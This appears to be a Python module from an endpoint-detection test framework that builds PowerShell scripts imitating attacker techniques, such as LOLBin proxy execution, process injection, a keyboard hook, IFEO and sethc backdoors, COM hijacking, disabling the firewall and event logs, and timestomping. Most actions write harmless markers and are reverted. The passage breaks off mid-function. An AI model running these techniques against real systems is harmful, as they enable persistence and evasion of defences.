# modules/xdr_orchestration/activities.py
#
# The 25 "advanced behaviour" payloads: real endpoint actions that are NOT Atomic
# Red Team tests, run over the same WinRM channel as the rest of the builtins.
#
# They exist because the agent's strongest detections are behavioural (BTP / BIOC),
# and the shipped stories only covered a slice of them. Each payload is a fixed,
# reviewed PowerShell script: no caller-supplied code, the only input is a validated
# `tag` (1-16 lowercase alphanumerics), every interpolated value goes through `_q`.
#
# Contract (identical to payloads.py):
#   execute(params) -> PowerShell text that prints ONE compact JSON line
#   cleanup(params) -> PowerShell text that removes what execute created
#   judge(rc, out)  -> (ok, detail); BLOCKED COUNTS AS SUCCESS (a prevented action
#                      is still the detection we came for)
#
# Artifacts live under C:\Users\Public\Downloads -- deliberately OUTSIDE the Atomic
# allow-list paths, so the agent's malware/behaviour engines evaluate them. Every
# payload that writes a file, a registry key, a service or a proxy rule removes it
# again (cleanup, and self-revert where the action must be undone immediately).
#
# Session note: builtins run under wsmprovhost (session 0). Files, registry, WMI,
# DCOM, compilers and LOLBins behave normally. Screen capture, the low-level
# keyboard hook and the wallpaper change may not produce visible output there; the
# payloads still make the API call (which is the telemetry) and report the outcome.

import base64
import hashlib
import re

DROP_DIR = r"C:\Users\Public\Downloads"

# Kickstarter staging dir (kickstarter.py Stage-ExtraTools writes here). The staged
# payloads below run a tool from this directory and fail loudly-but-honestly when it
# is absent: "not staged" is a setup gap, not a detection.
TOOLS_DIR = r"C:\ProgramData\LogSim"
PSEXEC = TOOLS_DIR + r"\PsExec64.exe"
NMAP = TOOLS_DIR + r"\nmap\nmap.exe"
SEVENZR = TOOLS_DIR + r"\7zr.exe"
PLINK = TOOLS_DIR + r"\plink.exe"
WINPEAS = TOOLS_DIR + r"\winPEASx64.exe"

_SAFE_TAG = re.compile(r"^[a-z0-9]{1,16}$")


def _q(value) -> str:
    """PowerShell single-quoted literal (no expansion inside single quotes)."""
    return "'" + str(value).replace("'", "''") + "'"


def _h() -> str:
    return "$ProgressPreference='SilentlyContinue'; $ErrorActionPreference='Continue'\n"


def _p(tag: str, name: str) -> str:
    return DROP_DIR + "\\" + f"logsim-{tag}-{name}"


def _guid(tag: str, salt: str) -> str:
    """Deterministic GUID per (tag, salt) so cleanup can rebuild the same key."""
    h = hashlib.md5(f"logsim-{salt}-{tag}".encode()).hexdigest()
    return "{" + f"{h[0:8]}-{h[8:12]}-{h[12:16]}-{h[16:20]}-{h[20:32]}" + "}"


def _rm_cleanup(paths_fn):
    """Cleanup that deletes the files/dirs `paths_fn(params)` returns."""
    def cleanup(params):
        joined = ",".join(_q(p) for p in paths_fn(params))
        return (
            "foreach ($p in @(" + joined + ")) { if (Test-Path $p) { "
            "Remove-Item -Force -Recurse $p -ErrorAction SilentlyContinue } }\n"
            "@{ removed = $true } | ConvertTo-Json -Compress\n"
        )
    return cleanup


def _reg_cleanup(keys_fn):
    """Cleanup that deletes the registry keys `keys_fn(params)` returns."""
    def cleanup(params):
        joined = ",".join(_q(k) for k in keys_fn(params))
        return (
            "foreach ($k in @(" + joined + ")) { if (Test-Path $k) { "
            "Remove-Item -Path $k -Recurse -Force -ErrorAction SilentlyContinue } }\n"
            "@{ removed = $true } | ConvertTo-Json -Compress\n"
        )
    return cleanup


def _judge(label: str):
    """Standard judge: a reported exec_error is a blocked attempt, still success."""
    def judge(rc, out):
        if not out:
            return False, f"no result from payload (rc={rc})"
        if out.get("exec_error"):
            return True, f"{label} attempted — blocked/failed ({str(out['exec_error'])[:100]})"
        return True, f"{label}: {out.get('result') or 'executed'}"
    return judge


# ══════════════════════════════════════════════════════════════════════════════
# Execution / proxy execution
# ══════════════════════════════════════════════════════════════════════════════

def _cmstp_inf_execute(params):
    tag = params["tag"]
    inf, marker = _p(tag, "cmstp.inf"), _p(tag, "cmstp.marker")
    body = (
        "[version]\r\nSignature=$chicago$\r\nAdvancedINF=2.5\r\n\r\n"
        "[DefaultInstall]\r\nRunPreSetupCommands=LogSimPre\r\n\r\n"
        "[LogSimPre]\r\n"
        f"cmd.exe /c echo cmstp-{tag}>{marker}\r\n"
    )
    return (
        _h() +
        "$inf = " + _q(inf) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'cmstp_inf'; inf = $inf }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $inf) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $inf -Value " + _q(body) + " -Encoding ASCII\n"
        # cmstp can block on a consent prompt, and session 0 cannot answer one, so
        # never -Wait: fire it, give the INF time to run, then end it.
        "try { $p = Start-Process -FilePath 'cmstp.exe' -ArgumentList '/s',$inf "
        "-PassThru -WindowStyle Hidden -ErrorAction Stop; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 8\n"
        "if ($p -and -not $p.HasExited) { try { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue } catch {} }\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'cmstp ran the INF RunPreSetupCommands' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _rundll32_shellexec_execute(params):
    tag = params["tag"]
    marker = _p(tag, "rundll32.marker")
    return (
        _h() +
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'rundll32_shellexec'; marker = $marker }\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "try { $p = Start-Process -FilePath 'rundll32.exe' -ArgumentList "
        "'shell32.dll,ShellExec_RunDLL','cmd.exe','/c',"
        f"('echo rundll32-{tag} > ' + $marker) "
        "-PassThru -WindowStyle Hidden -Wait -ErrorAction Stop; "
        "$r.rc = $p.ExitCode; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'rundll32 ShellExec_RunDLL spawned the child' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _wmic_xsl_execute(params):
    tag = params["tag"]
    xsl, marker = _p(tag, "wmic.xsl"), _p(tag, "wmic.marker")
    body = (
        "<?xml version='1.0'?>\n"
        "<xsl:stylesheet version=\"1.0\" "
        "xmlns:xsl=\"http://www.w3.org/1999/XSL/Transform\" "
        "xmlns:ms=\"urn:schemas-microsoft-com:xslt\" "
        "xmlns:user=\"http://logsim.local\">\n"
        "<ms:script implements-prefix=\"user\" language=\"JScript\">\n"
        "<![CDATA[\n"
        "function run() {\n"
        "  var sh = new ActiveXObject('WScript.Shell');\n"
        f"  sh.Run('cmd.exe /c echo wmicxsl-{tag}>{marker}', 0, true);\n"
        "  return 'ok';\n"
        "}\n"
        "]]>\n"
        "</ms:script>\n"
        "<xsl:template match=\"/\"><xsl:value-of select=\"user:run()\"/></xsl:template>\n"
        "</xsl:stylesheet>\n"
    )
    return (
        _h() +
        "$xsl = " + _q(xsl) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'wmic_xsl'; xsl = $xsl }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $xsl) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $xsl -Value " + _q(body) + " -Encoding ASCII\n"
        "try { $p = Start-Process -FilePath 'wmic.exe' -ArgumentList 'process','list',('/format:' + $xsl) "
        "-PassThru -WindowStyle Hidden -Wait -ErrorAction Stop; "
        "$r.rc = $p.ExitCode; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'wmic loaded the XSL and ran its JScript' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _certutil_decode_execute(params):
    tag = params["tag"]
    b64, bat, marker = (_p(tag, "decode.b64"), _p(tag, "decoded.bat"),
                        _p(tag, "certutil.marker"))
    return (
        _h() +
        "$b64 = " + _q(b64) + "\n"
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'certutil_decode'; payload = $bat }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $bat) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        f"$script = \"@echo off`r`necho certutil-{tag}>$marker`r`n\"\n"
        "$enc = [Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes($script))\n"
        "Set-Content -Path $b64 -Value $enc -Encoding ASCII\n"
        "try { & certutil.exe -decode -f $b64 $bat 2>&1 | Out-Null; $r.decoded = Test-Path $bat } "
        "catch { $r.decoded = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.decoded) {\n"
        "  try { $p = Start-Process -FilePath 'cmd.exe' -ArgumentList '/c',$bat "
        "-PassThru -WindowStyle Hidden -Wait -ErrorAction Stop; $r.rc = $p.ExitCode; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "}\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'certutil decoded the script and it ran' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _csc_compile_execute(params):
    tag = params["tag"]
    src, exe, marker = (_p(tag, "compile.cs"), _p(tag, "compiled.exe"),
                        _p(tag, "csc.marker"))
    source = (
        "using System;\n"
        "class LogSimPayload {\n"
        "  static void Main() {\n"
        '    System.IO.File.WriteAllText(@"' + marker + '", "csc-' + tag + '");\n'
        "  }\n"
        "}\n"
    )
    return (
        _h() +
        "$src = " + _q(src) + "\n"
        "$exe = " + _q(exe) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'csc_compile'; source = $src; exe = $exe }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $src) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $src -Value " + _q(source) + " -Encoding ASCII\n"
        "$csc = 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe'\n"
        "if (-not (Test-Path $csc)) { $csc = 'C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\csc.exe' }\n"
        "$r.compiler = $csc\n"
        "if (Test-Path $csc) {\n"
        "  try { $p = Start-Process -FilePath $csc -ArgumentList '/nologo',('/out:' + $exe),$src "
        "-PassThru -WindowStyle Hidden -Wait -ErrorAction Stop; $r.rc = $p.ExitCode; $r.compiled = Test-Path $exe } "
        "catch { $r.compiled = $false; $r.exec_error = $_.Exception.Message }\n"
        "} else { $r.compiled = $false; $r.exec_error = 'csc.exe not found under .NET Framework v4' }\n"
        "if ($r.compiled) {\n"
        "  try { $p2 = Start-Process -FilePath $exe -PassThru -WindowStyle Hidden -Wait -ErrorAction Stop; "
        "$r.executed = $true } catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "}\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'csc compiled and ran the payload' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _cscript_vbs_execute(params):
    tag = params["tag"]
    vbs, marker = _p(tag, "script.vbs"), _p(tag, "cscript.marker")
    body = (
        "Set sh = CreateObject(\"WScript.Shell\")\r\n"
        f"sh.Run \"cmd.exe /c echo cscript-{tag}>\" & Chr(34) & \"{marker}\" & Chr(34), 0, True\r\n"
    )
    return (
        _h() +
        "$vbs = " + _q(vbs) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'cscript_vbs'; script = $vbs }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $vbs) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $vbs -Value " + _q(body) + " -Encoding ASCII\n"
        "try { $p = Start-Process -FilePath 'cscript.exe' -ArgumentList '//nologo',$vbs "
        "-PassThru -WindowStyle Hidden -Wait -ErrorAction Stop; "
        "$r.rc = $p.ExitCode; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'cscript ran the VBScript and it spawned a child' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


# ══════════════════════════════════════════════════════════════════════════════
# Credential access
# ══════════════════════════════════════════════════════════════════════════════

_INJECT_CS = """
using System;
using System.Runtime.InteropServices;
public class LogSimInj {
  [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
  [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
  [DllImport("kernel32.dll", SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, uint s, out uint w);
  [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr f, IntPtr p, uint fl, out uint id);
  [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
  public static string Run(int pid) {
    IntPtr h = OpenProcess(0x1F0FFF, false, pid);
    if (h == IntPtr.Zero) return "OpenProcess failed: " + Marshal.GetLastWin32Error();
    IntPtr mem = VirtualAllocEx(h, IntPtr.Zero, 0x1000, 0x3000, 0x40);
    if (mem == IntPtr.Zero) { CloseHandle(h); return "VirtualAllocEx failed: " + Marshal.GetLastWin32Error(); }
    byte[] code = new byte[] { 0xC3 };
    uint written;
    if (!WriteProcessMemory(h, mem, code, 1, out written)) { CloseHandle(h); return "WriteProcessMemory failed: " + Marshal.GetLastWin32Error(); }
    uint tid;
    IntPtr th = CreateRemoteThread(h, IntPtr.Zero, 0, mem, IntPtr.Zero, 0, out tid);
    string res = (th == IntPtr.Zero) ? "CreateRemoteThread failed: " + Marshal.GetLastWin32Error()
                                     : "remote thread " + tid + " at 0x" + mem.ToInt64().ToString("X");
    if (th != IntPtr.Zero) CloseHandle(th);
    CloseHandle(h);
    return res;
  }
}
"""


def _remote_thread_inject_execute(params):
    tag = params["tag"]
    pidfile = _p(tag, "notepad.pid")
    return (
        _h() +
        "$r = [ordered]@{ technique = 'remote_thread_inject' }\n"
        "try { Add-Type -TypeDefinition " + _q(_INJECT_CS) + " -ErrorAction Stop } "
        "catch { $r.exec_error = 'Add-Type failed: ' + $_.Exception.Message }\n"
        "try {\n"
        "  $np = Start-Process -FilePath 'notepad.exe' -PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "  Set-Content -Path " + _q(pidfile) + " -Value $np.Id -Encoding ASCII\n"
        "  Start-Sleep -Seconds 2\n"
        "  $r.target_pid = $np.Id\n"
        "  $r.result = [LogSimInj]::Run($np.Id)\n"
        "  $r.injected = $r.result -like 'remote thread*'\n"
        "  try { Stop-Process -Id $np.Id -Force -ErrorAction SilentlyContinue } catch {}\n"
        "} catch { $r.injected = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _cred_store_enum_execute(params):
    return (
        _h() +
        "$r = [ordered]@{ technique = 'cred_store_enum' }\n"
        "try { $c = (& cmdkey.exe /list 2>&1 | Out-String); $r.cmdkey_lines = @($c -split \"`r?`n\" | Where-Object { $_ }).Count } "
        "catch { $r.cmdkey_lines = 0; $r.exec_error = $_.Exception.Message }\n"
        "try { $v = (& vaultcmd.exe /listcreds:\"Windows Credentials\" /all 2>&1 | Out-String); "
        "$r.vault_lines = @($v -split \"`r?`n\" | Where-Object { $_ }).Count } "
        "catch { $r.vault_lines = 0; $r.exec_error = $_.Exception.Message }\n"
        "$r.result = 'enumerated credential stores (read-only)'\n"
        "$r | ConvertTo-Json -Compress\n"
    )


_KEYBOARD_CS = """
using System;
using System.Runtime.InteropServices;
public class LogSimKB {
  private delegate IntPtr HookProc(int nCode, IntPtr wParam, IntPtr lParam);
  [DllImport("user32.dll", SetLastError=true)] private static extern IntPtr SetWindowsHookEx(int id, HookProc cb, IntPtr mod, uint tid);
  [DllImport("user32.dll")] private static extern bool UnhookWindowsHookEx(IntPtr h);
  [DllImport("user32.dll")] private static extern IntPtr CallNextHookEx(IntPtr h, int n, IntPtr w, IntPtr l);
  public static int Count = 0;
  private static HookProc _proc = Hook;
  private static IntPtr _hook = IntPtr.Zero;
  private static IntPtr Hook(int nCode, IntPtr wParam, IntPtr lParam) {
    if (nCode >= 0) { Count++; }
    return CallNextHookEx(_hook, nCode, wParam, lParam);
  }
  public static string Start() {
    _hook = SetWindowsHookEx(13, _proc, IntPtr.Zero, 0);
    return (_hook == IntPtr.Zero) ? "SetWindowsHookEx failed: " + Marshal.GetLastWin32Error() : "hooked";
  }
  public static string Stop() {
    if (_hook != IntPtr.Zero) { UnhookWindowsHookEx(_hook); _hook = IntPtr.Zero; }
    return "unhooked; events=" + Count;
  }
}
"""


def _keyboard_hook_execute(params):
    tag = params["tag"]
    log = _p(tag, "keyboard.log")
    return (
        _h() +
        "$r = [ordered]@{ technique = 'keyboard_hook' }\n"
        "try { Add-Type -AssemblyName System.Windows.Forms -ErrorAction Stop; "
        "Add-Type -TypeDefinition " + _q(_KEYBOARD_CS) +
        " -ReferencedAssemblies System.Windows.Forms -ErrorAction Stop } "
        "catch { $r.exec_error = 'Add-Type failed: ' + $_.Exception.Message }\n"
        "try {\n"
        "  $r.hook = [LogSimKB]::Start()\n"
        "  $sw = [Diagnostics.Stopwatch]::StartNew()\n"
        "  while ($sw.Elapsed.TotalSeconds -lt 15) { "
        "[System.Windows.Forms.Application]::DoEvents(); Start-Sleep -Milliseconds 50 }\n"
        "  $r.stop = [LogSimKB]::Stop()\n"
        "  Set-Content -Path " + _q(log) + " -Value $r.stop -Encoding ASCII\n"
        "  $r.result = 'WH_KEYBOARD_LL installed for 15s: ' + $r.stop\n"
        "} catch { $r.exec_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


# ══════════════════════════════════════════════════════════════════════════════
# Persistence
# ══════════════════════════════════════════════════════════════════════════════

def _ifeo_key(image: str) -> str:
    return ("HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\"
            f"Image File Execution Options\\{image}")


def _ifeo_payload(tag, image, label):
    marker = _p(tag, f"{label}.marker")
    key = _ifeo_key(image)
    return (
        _h() +
        "$key = " + _q(key) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = " + _q(label) + "; key = $key }\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "try {\n"
        "  New-Item -Path $key -Force | Out-Null\n"
        "  $dbg = 'cmd.exe /c echo " + label + f"-{tag}>' + $marker\n"
        "  Set-ItemProperty -Path $key -Name Debugger -Value $dbg\n"
        "  $r.debugger = $dbg\n"
        "  $r.key_set = $true\n"
        "} catch { $r.key_set = $false; $r.exec_error = $_.Exception.Message }\n"
        "try { Start-Process -FilePath " + _q(image) +
        " -PassThru -WindowStyle Hidden -ErrorAction SilentlyContinue | Out-Null } catch {}\n"
        "Start-Sleep -Seconds 3\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'IFEO debugger ran on " + image + "' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _ifeo_debugger_execute(params):
    return _ifeo_payload(params["tag"], "notepad.exe", "ifeo")


def _accessibility_backdoor_execute(params):
    return _ifeo_payload(params["tag"], "sethc.exe", "sethc")


def _active_setup_execute(params):
    tag = params["tag"]
    key = ("HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Active Setup\\"
           f"Installed Components\\{_guid(tag, 'activesetup')}")
    marker = _p(tag, "activesetup.marker")
    return (
        _h() +
        "$key = " + _q(key) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'active_setup'; key = $key }\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "try {\n"
        "  New-Item -Path $key -Force | Out-Null\n"
        "  Set-ItemProperty -Path $key -Name StubPath -Value (" + _q(f"cmd.exe /c echo activesetup-{tag}>") + " + $marker)\n"
        "  Set-ItemProperty -Path $key -Name Version -Value '1,0,0,0'\n"
        "  $r.key_set = $true\n"
        "  $r.stub = (Get-ItemProperty -Path $key -Name StubPath).StubPath\n"
        "} catch { $r.key_set = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.key_set) { $r.result = 'Active Setup StubPath registered' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _com_hijack_execute(params):
    tag = params["tag"]
    guid = _guid(tag, "com")
    sct = _p(tag, "hijack.sct")
    marker = _p(tag, "comhijack.marker")
    sct_url = "file:///" + sct.replace("\\", "/")
    body = (
        "<?XML version=\"1.0\"?>\r\n"
        "<scriptlet>\r\n"
        f"<registration progid=\"LogSim.{tag}\" classid=\"{guid}\">\r\n"
        "<script language=\"JScript\"><![CDATA[var x = 1;]]></script>\r\n"
        "</registration>\r\n"
        "<script language=\"JScript\"><![CDATA[\r\n"
        "var sh = new ActiveXObject(\"WScript.Shell\");\r\n"
        f"sh.Run(\"cmd.exe /c echo comhijack-{tag}>{marker}\", 0, true);\r\n"
        "]]></script>\r\n"
        "</scriptlet>\r\n"
    )
    return (
        _h() +
        "$sct = " + _q(sct) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$guid = " + _q(guid) + "\n"
        "$key = 'HKCU:\\Software\\Classes\\CLSID\\' + $guid + '\\InprocServer32'\n"
        "$r = [ordered]@{ technique = 'com_hijack'; clsid = $guid; key = $key }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $sct) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $sct -Value " + _q(body) + " -Encoding ASCII\n"
        "try {\n"
        "  New-Item -Path $key -Force | Out-Null\n"
        "  Set-Item -Path $key -Value 'C:\\Windows\\System32\\scrobj.dll'\n"
        "  Set-ItemProperty -Path $key -Name 'ScriptletURL' -Value " + _q(sct_url) + "\n"
        "  $r.key_set = $true\n"
        "} catch { $r.key_set = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.key_set) {\n"
        "  try { $o = [Activator]::CreateInstance([type]::GetTypeFromCLSID([guid]$guid)); "
        "$r.loaded = ($o -ne $null) } catch { $r.loaded = $false; $r.exec_error = $_.Exception.Message }\n"
        "}\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'COM scriptlet loaded and ran' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


# ══════════════════════════════════════════════════════════════════════════════
# Defense evasion
# ══════════════════════════════════════════════════════════════════════════════

def _firewall_disable_execute(params):
    return (
        _h() +
        "$r = [ordered]@{ technique = 'firewall_disable' }\n"
        "try { $r.before = ((& netsh.exe advfirewall show allprofiles state 2>&1 | Out-String).Trim() -replace \"`r?`n\",' | ') } catch {}\n"
        "try { $p = Start-Process -FilePath 'netsh.exe' -ArgumentList 'advfirewall','set','allprofiles','state','off' "
        "-PassThru -WindowStyle Hidden -Wait -ErrorAction Stop; $r.off_rc = $p.ExitCode; $r.disabled = ($p.ExitCode -eq 0) } "
        "catch { $r.disabled = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 2\n"
        "try { $p2 = Start-Process -FilePath 'netsh.exe' -ArgumentList 'advfirewall','set','allprofiles','state','on' "
        "-PassThru -WindowStyle Hidden -Wait -ErrorAction Stop; $r.on_rc = $p2.ExitCode; $r.reverted = ($p2.ExitCode -eq 0) } "
        "catch { $r.reverted = $false; $r.exec_error = $_.Exception.Message }\n"
        "try { $r.after = ((& netsh.exe advfirewall show allprofiles state 2>&1 | Out-String).Trim() -replace \"`r?`n\",' | ') } catch {}\n"
        "if ($r.disabled) { $r.result = 'firewall disabled then re-enabled' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _event_channel_disable_execute(params):
    channel = "Microsoft-Windows-PowerShell/Operational"
    return (
        _h() +
        "$chan = " + _q(channel) + "\n"
        "$r = [ordered]@{ technique = 'event_channel_disable'; channel = $chan }\n"
        "$before = (& wevtutil.exe gl $chan 2>&1 | Out-String)\n"
        "$r.was_enabled = ($before -match 'enabled: true')\n"
        "& wevtutil.exe sl $chan /e:false 2>&1 | Out-Null\n"
        "$rc = $LASTEXITCODE\n"
        "$r.disable_rc = $rc\n"
        "$r.disabled = ($rc -eq 0)\n"
        "Start-Sleep -Seconds 2\n"
        "& wevtutil.exe sl $chan /e:true 2>&1 | Out-Null\n"
        "$rc2 = $LASTEXITCODE\n"
        "$r.enable_rc = $rc2\n"
        "$r.reverted = ($rc2 -eq 0)\n"
        "if (-not $r.reverted) { $r.exec_error = 'channel may be left disabled -- re-enable it manually' }\n"
        "if ($r.disabled) { $r.result = 'PowerShell/Operational channel disabled then re-enabled' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _acl_everyone_full_execute(params):
    tag = params["tag"]
    d = _p(tag, "acl")
    return (
        _h() +
        "$dir = " + _q(d) + "\n"
        "$r = [ordered]@{ technique = 'acl_everyone_full'; dir = $dir }\n"
        "New-Item -ItemType Directory -Force -Path $dir | Out-Null\n"
        "Set-Content -Path (Join-Path $dir 'marker.txt') -Value 'logsim acl' -Encoding ASCII\n"
        "try {\n"
        "  & icacls.exe $dir '/grant' '*S-1-1-0:(OI)(CI)F' 2>&1 | Out-Null\n"
        "  $r.granted = ($LASTEXITCODE -eq 0)\n"
        "  $acl = (& icacls.exe $dir 2>&1 | Out-String)\n"
        "  $r.everyone_present = ($acl -match 'Everyone' -or $acl -match 'S-1-1-0')\n"
        "} catch { $r.granted = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 2\n"
        "try { & icacls.exe $dir '/remove:g' '*S-1-1-0' 2>&1 | Out-Null; $r.reverted = ($LASTEXITCODE -eq 0) } catch {}\n"
        "if ($r.granted) { $r.result = 'Everyone:F granted then removed' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _timestomp_execute(params):
    tag = params["tag"]
    f = _p(tag, "timestomp.txt")
    return (
        _h() +
        "$f = " + _q(f) + "\n"
        "$r = [ordered]@{ technique = 'timestomp'; file = $f }\n"
        "try {\n"
        "  Set-Content -Path $f -Value ('timestomp-' + " + _q(tag) + ") -Encoding ASCII\n"
        "  $fake = [datetime]'2019-03-04 05:06:07'\n"
        "  $i = Get-Item $f\n"
        "  $r.before = $i.LastWriteTime.ToString('o')\n"
        "  $i.CreationTime = $fake; $i.LastWriteTime = $fake; $i.LastAccessTime = $fake\n"
        "  $j = Get-Item $f\n"
        "  $r.after = $j.LastWriteTime.ToString('o')\n"
        "  $r.stomped = ($j.LastWriteTime.Year -eq 2019)\n"
        "} catch { $r.stomped = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.stomped) { $r.result = 'timestamps backdated to 2019-03-04' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _ads_hidden_execute(params):
    tag = params["tag"]
    f = _p(tag, "ads-carrier.txt")
    return (
        _h() +
        "$f = " + _q(f) + "\n"
        "$r = [ordered]@{ technique = 'ads_hidden'; carrier = $f }\n"
        "try {\n"
        "  Set-Content -Path $f -Value 'carrier' -Encoding ASCII\n"
        "  Set-Content -Path $f -Stream logsim -Value ('hidden-' + " + _q(tag) + ") -Encoding ASCII\n"
        "  $s = Get-Item -Path $f -Stream logsim -ErrorAction Stop\n"
        "  $r.stream = $s.Stream\n"
        "  $r.bytes = $s.Length\n"
        "  $r.created = $true\n"
        "} catch { $r.created = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.created) { $r.result = 'alternate data stream logsim created' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _motw_remove_execute(params):
    tag = params["tag"]
    f = _p(tag, "motw.txt")
    return (
        _h() +
        "$f = " + _q(f) + "\n"
        "$r = [ordered]@{ technique = 'motw_remove'; file = $f }\n"
        "try {\n"
        "  Set-Content -Path $f -Value 'downloaded content' -Encoding ASCII\n"
        "  $z = \"[ZoneTransfer]`r`nZoneId=3`r`nReferrerUrl=http://example.invalid/logsim`r`n\"\n"
        "  Set-Content -Path $f -Stream Zone.Identifier -Value $z -Encoding ASCII\n"
        "  $r.zone_written = [bool](Get-Item -Path $f -Stream Zone.Identifier -ErrorAction SilentlyContinue)\n"
        "  Unblock-File -Path $f -ErrorAction Stop\n"
        "  $r.zone_removed = -not [bool](Get-Item -Path $f -Stream Zone.Identifier -ErrorAction SilentlyContinue)\n"
        "} catch { $r.exec_error = $_.Exception.Message }\n"
        "if ($r.zone_written) { $r.result = 'Zone.Identifier written then removed by Unblock-File' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


# ══════════════════════════════════════════════════════════════════════════════
# Collection / discovery / impact
# ══════════════════════════════════════════════════════════════════════════════

def _screen_capture_execute(params):
    tag = params["tag"]
    png = _p(tag, "screen.png")
    return (
        _h() +
        "$png = " + _q(png) + "\n"
        "$r = [ordered]@{ technique = 'screen_capture'; png = $png }\n"
        "try {\n"
        "  Add-Type -AssemblyName System.Windows.Forms -ErrorAction Stop\n"
        "  Add-Type -AssemblyName System.Drawing -ErrorAction Stop\n"
        "  $b = [System.Windows.Forms.SystemInformation]::VirtualScreen\n"
